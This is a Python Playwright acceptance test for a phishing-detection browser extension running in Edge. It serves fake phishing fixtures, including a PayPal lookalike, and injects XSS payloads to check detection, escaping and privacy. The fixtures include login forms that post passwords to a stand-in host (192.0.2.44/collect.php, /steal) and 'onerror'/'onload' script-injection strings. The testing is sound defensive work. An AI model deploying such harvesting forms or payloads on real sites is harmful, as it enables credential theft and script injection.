import http.server
import json
import os
import shutil
import tempfile
import threading
import time
from playwright.sync_api import sync_playwright

ROOT = r"C:\Users\DURGA\.gemini\antigravity\scratch\phishingan"
EXT_DIR = os.path.join(ROOT, "releases", "phishingan_v6_1", "extension")
AUD = os.path.join(ROOT, "releases", "phishingan_v6_1", "final_browser_acceptance")
SCREEN_DIR = os.path.join(AUD, "screenshots")
OUT = os.path.join(AUD, "logs", "edge_full_acceptance_v6_1.json")
EDGE_EXE = r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe"
os.makedirs(SCREEN_DIR, exist_ok=True)
os.makedirs(os.path.dirname(OUT), exist_ok=True)

FIXTURES = {
    "/benign.html": "<!doctype html><html><head><title>Team Docs</title></head><body><h1>Quarterly Roadmap</h1><p>Welcome to the engineering documentation portal. Next meeting is Friday at 10 AM.</p></body></html>",
    "/phish.html": """<!doctype html><html><head><title><img src=x onerror=window.__xss=1>PayPal</title></head><body>
      <h1>Verify your PayPal account immediately</h1>
      <p>Suspended in 24 hours. Enter password at http://paypal-verify-login.tk/secure.</p>
      <form method="post" action="http://192.0.2.44/collect.php"><input type="password" name="pw" value="SECRET_PW_999"></form>
    </body></html>""",
    "/spa.html": """<!doctype html><html><head><title>SPA App</title></head><body>
      <div id="app"><h1>Home</h1></div>
      <script>
        window.__showLogin = () => {
          history.pushState({}, '', '/login');
          document.getElementById('app').innerHTML = '<h1>Sign in</h1><form method="post" action="http://192.0.2.44/steal"><input type="password"></form>';
        };
        window.__showSafe = () => {
          history.pushState({}, '', '/about');
          document.getElementById('app').innerHTML = '<h1>About Us</h1><p>Public information page.</p>';
        };
        setTimeout(window.__showLogin, 350);
      </script>
    </body></html>""",
    "/big.html": "<!doctype html><html><body>" + "".join(f"<a href='https://news.example.org/p/{i}'>Item {i}</a> " for i in range(500)) + "</body></html>",
}

class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.end_headers()
        self.wfile.write(FIXTURES.get(self.path, "<html><body>OK</body></html>").encode("utf-8"))
    def log_message(self, *a): pass

def main():
    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
    port = srv.server_address[1]
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    prof = tempfile.mkdtemp(prefix="pgv61_edge_acc_")
    console_errors, ext_reqs = [], []
    report = {"browser": "Microsoft Edge", "extension_dir": EXT_DIR}
    try:
        with sync_playwright() as p:
            ctx = p.chromium.launch_persistent_context(
                prof, executable_path=EDGE_EXE, headless=False,
                args=[
                    f"--disable-extensions-except={EXT_DIR}",
                    f"--load-extension={EXT_DIR}",
                    "--no-first-run", "--no-default-browser-check", "--headless=new",
                ],
            )
            report["browser_version"] = ctx.browser.version if ctx.browser else "unknown"
            ctx.on("request", lambda r: ext_reqs.append(r.url) if r.url.startswith("http") and "127.0.0.1" not in r.url and "localhost" not in r.url else None)
            ctx.on("page", lambda pg: pg.on("pageerror", lambda err: console_errors.append(str(err))))

            sw = ctx.service_workers[0] if ctx.service_workers else ctx.wait_for_event("serviceworker", timeout=20000)
            ext_id = sw.url.split("/")[2]
            report["ext_id"] = ext_id

            # 1. Model load timing
            t_ml = time.monotonic()
            sw.evaluate("() => ensureModel()")
            report["model_load_ms"] = round((time.monotonic() - t_ml) * 1000, 1)

            # 2. Benign site check (no banner)
            pb = ctx.new_page()
            pb.goto(f"http://127.0.0.1:{port}/benign.html", wait_until="load")
            pb.wait_for_timeout(1200)
            report["benign_no_banner"] = not pb.evaluate("() => Boolean(document.getElementById('phishingan-banner-host'))")

            # 3. Phishing login page + XSS title
            pp = ctx.new_page()
            t_b = time.monotonic()
            pp.goto(f"http://127.0.0.1:{port}/phish.html", wait_until="load")
            pp.wait_for_selector("#phishingan-banner-host", state="attached", timeout=15000)
            report["phish_banner_ms"] = round((time.monotonic() - t_b) * 1000, 1)
            report["phish_banner_present"] = True
            report["page_xss_fired"] = pp.evaluate("() => Boolean(window.__xss)")
            pp.screenshot(path=os.path.join(SCREEN_DIR, "edge_phish_v6_1.png"))

            # 4. SPA pushState login + safe removal
            spa = ctx.new_page()
            spa.goto(f"http://127.0.0.1:{port}/spa.html", wait_until="load")
            spa.wait_for_selector("#phishingan-banner-host", state="attached", timeout=15000)
            spa_login = True
            spa.evaluate("() => window.__showSafe()")
            spa.wait_for_timeout(1200)
            spa_removed = not spa.evaluate("() => Boolean(document.getElementById('phishingan-banner-host'))")
            report["spa"] = {"pushState_banner_detected": spa_login, "safe_nav_banner_removed": spa_removed}

            # 5. Popup opening, version & a11y
            pop = ctx.new_page()
            pop.set_viewport_size({"width": 420, "height": 640})
            pop.goto(f"chrome-extension://{ext_id}/popup.html", wait_until="load")
            pop.wait_for_timeout(500)
            report["popup"] = {
                "footer": pop.evaluate("() => (document.getElementById('footer')||{}).textContent||''"),
                "unlabeled": pop.evaluate("() => Array.from(document.querySelectorAll('button,select,input')).filter(el=>!el.innerText.trim()&&!el.getAttribute('aria-label')&&!el.getAttribute('title')).length"),
                "overflow_x": pop.evaluate("() => document.documentElement.scrollWidth > document.documentElement.clientWidth"),
            }
            pop.screenshot(path=os.path.join(SCREEN_DIR, "edge_popup_v6_1.png"))

            # 6. Dashboard XSS, 50-row pagination, search, warm reload perf & a11y
            sw.evaluate("""async () => {
                await chrome.storage.local.set({
                    pg_history: [{
                        id: 'xss1', timestamp: Date.now(),
                        host: '<img src=x onerror="window.__dash_xss=1">',
                        url: 'javascript:alert(1)',
                        verdict: 'phishing', risk_score: 99, mode: 'page',
                        reasons: ['<svg onload="window.__dash_xss=2">']
                    }],
                    pg_stats: { totalScans: 1, threatsDetected: 1, suspiciousCount: 0, emailScans: 0, urlScans: 1 }
                });
            }""")
            dash = ctx.new_page()
            dash.set_viewport_size({"width": 1200, "height": 720})
            dash.goto(f"chrome-extension://{ext_id}/dashboard.html", wait_until="load")
            dash.wait_for_timeout(400)
            dash_xss = dash.evaluate("() => Boolean(window.__dash_xss)")

            sw.evaluate("""async () => {
                const items = Array.from({ length: 50 }, (_, i) => ({
                    id: 'h' + i, timestamp: Date.now() - i*60000, host: 'site' + i + '.example.org',
                    url: 'hxxps://site' + i + '[.]example[.]org/path', verdict: i % 3 === 0 ? 'phishing' : 'legitimate',
                    risk_score: i % 3 === 0 ? 78 : 5, mode: 'page', reasons: ['Reason ' + i]
                }));
                await chrome.storage.local.set({ pg_history: items, pg_stats: { totalScans: 50, threatsDetected: 17, suspiciousCount: 0, emailScans: 10, urlScans: 40 } });
            }""")
            times = []
            for _ in range(5):
                t0 = time.monotonic()
                dash.reload(wait_until="domcontentloaded")
                dash.wait_for_selector("#history-wrap tbody tr", timeout=5000)
                times.append(round((time.monotonic() - t0) * 1000, 1))
            p1_rows = dash.evaluate("() => document.querySelectorAll('#history-wrap tbody tr').length")
            dash.fill("#search-history", "site12")
            dash.wait_for_timeout(120)
            s_rows = dash.evaluate("() => document.querySelectorAll('#history-wrap tbody tr').length")
            dash.fill("#search-history", "")
            dash.wait_for_timeout(120)
            dash.screenshot(path=os.path.join(SCREEN_DIR, "edge_dashboard_v6_1.png"))
            report["dashboard"] = {
                "dash_xss_fired": dash_xss,
                "warm_reload_50_ms": times,
                "warm_reload_median_ms": sorted(times)[len(times) // 2],
                "page1_rows": p1_rows,
                "search_site12_rows": s_rows,
                "unlabeled": dash.evaluate("() => Array.from(document.querySelectorAll('button,select,input')).filter(el=>!el.innerText.trim()&&!el.getAttribute('aria-label')&&!el.getAttribute('title')).length"),
            }

            # 7. SW security & feedback
            report["sw_security"] = sw.evaluate("""async () => {
                let bad = false;
                try { await handleScan(null, null); } catch { bad = true; }
                return {
                    blocks_proto: !ALLOWED_SETTING_KEYS.has('__proto__') && !ALLOWED_SETTING_KEYS.has('constructor'),
                    blocks_sync: !ALLOWED_SETTING_KEYS.has('dashboardSync') && !ALLOWED_SETTING_KEYS.has('dashboardUrl'),
                    invalid_payload_rejected: bad,
                };
            }""")

            # 8. Multi-tab rapid open/close
            tabs = []
            for _ in range(5):
                tp = ctx.new_page()
                tp.goto(f"http://127.0.0.1:{port}/big.html", wait_until="commit")
                tabs.append(tp)
            for tp in tabs:
                tp.close()
            report["multi_tab_sw_alive"] = bool(ctx.service_workers)

            # 9. Privacy & console
            store_dump = json.dumps(sw.evaluate("() => chrome.storage.local.get(null)"))
            report["privacy"] = {"external_requests": ext_reqs, "pw_leak": "SECRET_PW_999" in store_dump}
            report["console_errors"] = console_errors
            ctx.close()
    finally:
        srv.shutdown()
        shutil.rmtree(prof, ignore_errors=True)

    with open(OUT, "w", encoding="utf-8") as f:
        json.dump(report, f, indent=2)
    print(json.dumps(report, indent=2))

if __name__ == "__main__":
    main()
